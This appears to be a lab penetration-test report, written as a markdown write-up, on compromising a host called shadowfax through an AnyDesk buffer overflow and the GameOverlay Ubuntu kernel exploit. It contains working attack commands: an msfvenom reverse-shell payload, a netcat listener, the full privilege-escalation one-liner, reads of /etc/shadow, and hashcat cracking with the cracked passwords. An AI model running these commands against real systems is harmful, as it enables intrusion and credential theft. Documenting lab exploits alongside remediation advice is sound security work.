***

<div align="center">

░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░<br>
███████╗██╗░░██╗░█████╗░██████╗░░██████╗░██╗░░░░██╗███████╗░█████╗░██╗░░██╗<br>
██╔════╝██║░░██║██╔══██╗██╔══██╗██╔═══██╗██║░░░░██║██╔════╝██╔══██╗╚██╗██╔╝<br>
███████╗███████║███████║██║░░██║██║░░░██║██║░█╗░██║█████╗░░███████║░╚███╔╝░<br>
╚════██║██╔══██║██╔══██║██║░░██║██║░░░██║██║███╗██║██╔══╝░░██╔══██║░██╔██╗░<br>
███████║██║░░██║██║░░██║██████╔╝╚██████╔╝╚███╔███╔╝██║░░░░░██║░░██║██╔╝░██╗<br>
╚══════╝╚═╝░░╚═╝╚═╝░░╚═╝╚═════╝░░╚═════╝░░╚══╝╚══╝░╚═╝░░░░░╚═╝░░╚═╝╚═╝░░╚═╝<br>
░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░<br>
░░░░░░░░░░░░██████╗░███████╗██████╗░░██████╗░██████╗░████████╗░░░░░░░░░░░░░<br>
░░░░░░░░░░░░██╔══██╗██╔════╝██╔══██╗██╔═══██╗██╔══██╗╚══██╔══╝░░░░░░░░░░░░░<br>
░░░░░░░░░░░░██████╔╝█████╗░░██████╔╝██║░░░██║██████╔╝░░░██║░░░░░░░░░░░░░░░░<br>
░░░░░░░░░░░░██╔══██╗██╔══╝░░██╔═══╝░██║░░░██║██╔══██╗░░░██║░░░░░░░░░░░░░░░░<br>
░░░░░░░░░░░░██║░░██║███████╗██║░░░░░╚██████╔╝██║░░██║░░░██║░░░░░░░░░░░░░░░░<br>
░░░░░░░░░░░░╚═╝░░╚═╝╚══════╝╚═╝░░░░░░╚═════╝░╚═╝░░╚═╝░░░╚═╝░░░░░░░░░░░░░░░░<br>
░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░<br>
<h3> <b>Author:</b> <i>Isaiah River</i> </h3>

</div>

***

<div align="center">
<h1>Table of Contents</h1>
</div>

* [System information](#system-information)
* [Introduction](#introduction)
    * [Objectives](#objectives)
    * [Summary](#summary)
    * [Recommendations](#recommendations)
* [Scanning & Service Enumeration](#scanning--service-enumeration)
* [Vulnerability Detection](#vulnerability-detection)
* [Exploitation of Rivendell](#exploitation-of-rivendell)
* [Foothold on Shadowfax](#foothold-on-shadowfax)
* [Privilege Escalation](#privilege-escalation)
* [Capturing User Flags](#capturing-user-flags)
* [Clean Up](#clean-up)

## System information
| **Target Name:**      | _shadowfax.rivendell.org_ |
|-----------------------|---------------------------|
| **Operating System:** | _Ubuntu Server_           |
| **IP Address:**       | _10.0.6.52_               |
| **Open Ports:**       | _22/tcp, 7070/tcp_        |
| **Gateway:**          | _fw-rivendell.shire.org_  |

## Introduction

### Objectives
The primary objectives of this penetration test were to:

* Assess the security posture of the target system (shadowfax) located on the Rivendell network
* Identify potential vulnerabilities in remote access services
* Demonstrate exploitation techniques through AnyDesk vulnerability
* Evaluate privilege escalation possibilities through Ubuntu kernel exploits
* Provide actionable recommendations for security improvements

### Summary
This penetration test successfully compromised the target system through exploitation of vulnerabilities in the AnyDesk remote desktop application and subsequent privilege escalation via Ubuntu kernel vulnerability. The assessment revealed critical security weaknesses that allowed for complete system compromise, including:

* Successful pivot through Rivendell network using compromised credentials
* Enumeration of AnyDesk service running on non-standard port
* Exploitation of AnyDesk buffer overflow vulnerability (CVE-2020-16904)
* Initial foothold as theoden user through reverse shell
* Privilege escalation using GameOverlay Ubuntu kernel exploit (CVE-2023-2640/CVE-2023-32629)
* Capture of both user and root privileges

### Recommendations

Based on the findings of this vulnerability assessment, the following recommendations should be implemented immediately:

#### High Priority:

1. **Update AnyDesk** - Upgrade AnyDesk to the latest version to patch buffer overflow vulnerability (CVE-2020-16904)
2. **Kernel Updates** - Apply Ubuntu kernel patches to address GameOverlay privilege escalation (CVE-2023-2640, CVE-2023-32629)
3. **Network Segmentation** - Implement proper network segmentation to prevent lateral movement from compromised systems
4. **Credential Management** - Change all default and previously compromised credentials immediately

#### Medium Priority:

1. **Remote Desktop Security** - Implement multi-factor authentication for all remote access solutions
2. **User Namespace Restrictions** - Disable unprivileged user namespaces to prevent kernel exploits
3. **Monitoring and Logging** - Deploy comprehensive logging for remote access attempts and privilege escalation activities
4. **Regular Security Updates** - Establish a routine patching schedule for all system components

#### Low Priority:

1. **Port Hardening** - Move critical services away from default or easily discoverable ports
2. **Service Minimization** - Disable unnecessary remote desktop services when not in use
3. **Security Awareness** - Conduct training on the risks of remote access tools and proper credential hygiene

## Scanning & Service Enumeration

The enumeration phase began by establishing access to the Rivendell network through the compromised gateway fw-rivendell.shire.org using credentials obtained from previous assessments (_Figure 1.1_).

<div align="center">
<img src="https://github.com/user-attachments/assets/f6cd012d-5585-457c-92e0-f5e59b86939b" />
<br>
<b>Figure 1.1: SSH connection to fw-rivendell gateway</b> 
</div><br>

Initial port scanning using `netcat` revealed open ports on the target (_Figure 1.2_):

```bash
nc -zv 10.0.6.52 1-65535 2>&1 | grep succeeded
```

<div align="center">
<img src="https://github.com/user-attachments/assets/ee1589de-9f5c-46af-acff-09b6588d944d" />
<br>
<b>Figure 1.2: Netcat port scan revealing open ports</b>
</div><br>

Detailed service enumeration using `nmap` revealed (_Figure 1.3_):

* Port 22: OpenSSH service
* Port 7070: RealServer (filtered)

```bash
nmap -Pn 10.0.6.52 -p 7070
```

<div align="center">
<img src="https://github.com/user-attachments/assets/db0edbf5-dbc8-4532-8139-e3a97e40525b" />
<br>
<b>Figure 1.3: `nmap` scan results showing RealServer on port 7070</b>
</div><br>


## Vulnerability Detection

Following the enumeration phase, investigation of the RealServer service on port 7070 revealed it was actually AnyDesk remote desktop application. To investigate further, an SSL tunnel was established to examine the service certificate (_Figure 2.1_):

```bash
openssl s_client -connect 127.0.0.1:9111
```

<div align="center">
<img src="https://github.com/user-attachments/assets/2984690b-6bac-4d12-9a58-995b38734f50" />
<br>
<b>Figure 2.1: OpenSSL connection revealing AnyDesk Client certificate</b>
</div><br>

**Primary Vulnerabilities Identified:**

1. **AnyDesk Buffer Overflow Vulnerability**
   * **CVE**: CVE-2020-16904
   * **EDB-ID**: 49613
   * **Severity**: Critical
   * **Description**: Buffer overflow in AnyDesk allows remote code execution via specially crafted UDP packets
   * **Impact**: Remote code execution with user-level privileges

2. **Ubuntu Kernel Privilege Escalation**
   * **CVE**: CVE-2023-2640, CVE-2023-32629
   * **Severity**: Critical
   * **Description**: GameOverlay vulnerability in Ubuntu kernel allows unprivileged users to escalate privileges
   * **Impact**: Full root access through bypassed permission checks

By leveraging these vulnerabilities, complete system compromise was achievable through the following attack chain:
1. Establish port forwarding tunnel through Rivendell gateway
2. Exploit AnyDesk buffer overflow to establish initial access
3. Use Ubuntu kernel exploit for root access
4. Maintain persistence and capture system flags

## Exploitation of Rivendell

Access to the Shadowfax system required first pivoting through the Rivendell network. Credentials obtained from the previous Boromir assessment were utilized to gain access to fw-rivendell.shire.org:

**Network Gateway**: fw-rivendell.shire.org // 10.0.5.250

These credentials provided the necessary access point to reach systems on the internal Rivendell network, including the Shadowfax target at 10.0.6.52.

## Foothold on Shadowfax

The initial system compromise was achieved through exploitation of the AnyDesk buffer overflow vulnerability. The exploitation process required careful preparation and execution:

### Step 1: Connecting to `fw-rivendell`

First two connections were established to `fw-rivendell` to run the exploits without the need for a reverse tunnel back to my attacking machine.

```bash
ssh elrond@10.0.5.250
```

### Step 2: Exploit Preparation

The AnyDesk exploit (EDB-ID: 49613) was downloaded and modified for Python 3 compatibility. The exploit required generation of shellcode using msfvenom (_Figure 3.2_):

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.0.6.50 LPORT=4449 -b "\x00\x25\x26" -f python -v shellcode
```

<div align="center">
<img alt="{7214453C-844F-4D23-98E8-BB90D611BE32}" src="https://github.com/user-attachments/assets/2d39e2eb-9f9b-45c9-85f4-3dc41c30045a" />
<br>
<b>Figure 3.2: Msfvenom payload generation</b>
</div><br>

The generated shellcode was inserted into the exploit script, replacing the existing shellcode variable (_Figure 3.3_).

<div align="center">
<img alt="{E8288DB5-F95F-43C3-888D-551B33A4FEE9}" src="https://github.com/user-attachments/assets/03f7e434-567c-438f-9c97-29b7270cfa84" />
<br>
<b>Figure 3.3: Updated exploit script with new shellcode</b>
</div><br>

### Step 3: Listener Setup

On the Rivendell gateway (elrond@fw-rivendell), a netcat listener was established to catch the reverse shell (_Figure 3.4_):

```bash
nc -nlvp 4449
```

<div align="center">
<img alt="{1A8AA670-9B2D-4021-B06E-6141859F8884}" src="https://github.com/user-attachments/assets/2514f842-ada5-4ea6-a335-c8b9a33c855b" />
<br>
<b>Figure 3.4: Netcat listener waiting for connection</b>
</div><br>

### Step 4: Exploit Execution

With the listener active, the exploit was executed from the attacking machine (_Figure 3.5_):

```bash
python3 exploit.py
```

<div align="center">
<img alt="{982A666E-FAC5-4DC7-AB47-EC27B6680BDC}" src="https://github.com/user-attachments/assets/011f5489-fc9a-48fc-895e-8af257ddbb0b" />
<br>
<b>Figure 3.5: Exploit execution sending payload to target</b>
</div><br>

The exploit successfully triggered the buffer overflow, establishing a reverse shell connection to the Rivendell gateway as the `theoden` user (_Figure 3.6_).

<div align="center">
<img alt="{AD1D066E-115A-4D9D-A114-F6E49ACAE452}" src="https://github.com/user-attachments/assets/0d6cdbaa-6794-4621-8cd0-9469c045f99a" />
<br>
<b>Figure 3.6: Successful reverse shell as theoden user</b>
</div><br>

## Privilege Escalation

With initial access established as the theoden user, privilege escalation was required to achieve root access. The Ubuntu kernel version was identified as vulnerable to the GameOverlay exploit (CVE-2023-2640/CVE-2023-32629).

### Step 1: Exploit Download

The GameOverlay exploit was obtained from the public repository and prepared for execution.

**Exploit Source**: https://github.com/g1vi/CVE-2023-2640-CVE-2023-32629


### Step 2: Privilege Escalation Execution

The exploit leverages a vulnerability in Ubuntu's user namespace handling to bypass permission checks. The following command was executed from the theoden shell (_Figure 4.2_):

```bash
unshare -rm sh -c "mkdir l u w m && cp /u*/b*/p*3 l/;setcap cap_setuid+eip l/python3;mount -t overlay overlay -o rw,lowerdir=l,upperdir=u,workdir=w m && touch m/*;" && u/python3 -c 'import os;os.setuid(0);os.system("cp /bin/bash /var/tmp/bash && chmod 4755 /var/tmp/bash && /var/tmp/bash -p && rm -rf l m u w /var/tmp/bash")'
```

<div align="center">
<img alt="image" src="https://github.com/user-attachments/assets/c3c0286e-cd27-4874-8d62-72010811a9e6" />
<br>
<b>Figure 4.2: GameOverlay exploit execution resulting in root shell</b>
</div><br>

The exploit successfully bypassed kernel permission checks, elevating privileges to root.

## Capturing User Flags

With root access obtained through the privilege escalation exploit, system flags were accessible. Root access verification confirmed full administrative privileges (_Figure 5.1_):

```bash
whoami
id
pwd
```

<div align="center">
<img alt="image" src="https://github.com/user-attachments/assets/50761c12-34ea-41ba-b31c-d1ee4c0dffbe" />

<br>
<b>Figure 5.1: Root access verification</b>
</div><br>

### Password Hash Extraction

With root privileges, password hashes were extracted from `/etc/shadow` and `/etc/passwd` for offline cracking (_Figure 5.2_):

```bash
cat /etc/shadow
cat /etc/passwd
```

<div align="center">
<img alt="image" src="https://github.com/user-attachments/assets/20cbb343-7160-432c-b237-e433d804df64" />
<br>
<b>Figure 5.2: Password hash extraction from /etc/shadow and /etc/passwd</b>
</div><br>

### Unshadowing and Hash Cracking

The password and shadow files were combined using `unshadow` and cracked with hashcat (_Figure 5.3_):

```bash
unshadow passwd shadow > unshadow.txt
hashcat -m 1800 unshadow.txt rockyou.txt
```

<div align="center">
<img alt="image" src="https://github.com/user-attachments/assets/e3ba367a-20a3-4b56-9860-e969146331de" />

<br>
<b>Figure 5.3: Hashcat password cracking results</b>
</div><br>

**Cracked Credentials:**
- **theoden**: eowyn_rohan
- **root**: rohirrim

### Flag Capture

Root flag was captured from the standard location (_Figure 5.4_):

```bash
cat /root/root-flag.txt
```

User flag was also captured:

```bash
cat /home/theoden/user-flag.txt
```

<div align="center">
<img width="397" height="126" alt="image" src="https://github.com/user-attachments/assets/b33b6e53-1aba-4d20-9087-8338f5614dcb" />
<br>
<b>Figure 5.4: Root and user flag capture</b>
</div><br>

## Clean Up

Following completion of the penetration test, all traces of compromise were documented and prepared for removal:

* All reverse shell sessions were properly terminated
* Netcat listeners on Rivendell gateway were closed
* SSH tunnels were disconnected
* Exploit scripts and payloads were removed from attacking machine
* Modified system files were noted for administrator remediation
* All testing artifacts were accounted for

The target system requires administrator intervention to:
1. Update AnyDesk to the latest patched version
2. Apply Ubuntu kernel updates to address GameOverlay vulnerability
3. Reset all compromised passwords
4. Review system logs for unauthorized access attempts
5. Implement the security recommendations outlined in this report

---

## Conclusion

This penetration test successfully demonstrated a complete compromise of the Shadowfax target system through a multi-stage attack chain involving network pivoting, buffer overflow exploitation, and kernel privilege escalation.

**Critical Success Factors:**
1. Leveraging compromised credentials for network access
2. Port forwarding through gateway to reach internal services
3. Exploiting AnyDesk buffer overflow for initial access
4. Using Ubuntu kernel vulnerability for privilege escalation

The target system's vulnerabilities stem from outdated software (AnyDesk with known CVE), unpatched kernel vulnerabilities, weak passwords, and insufficient network segmentation. Implementation of the recommendations in this report will significantly improve the security posture of the Shadowfax system and the broader Rivendell network.

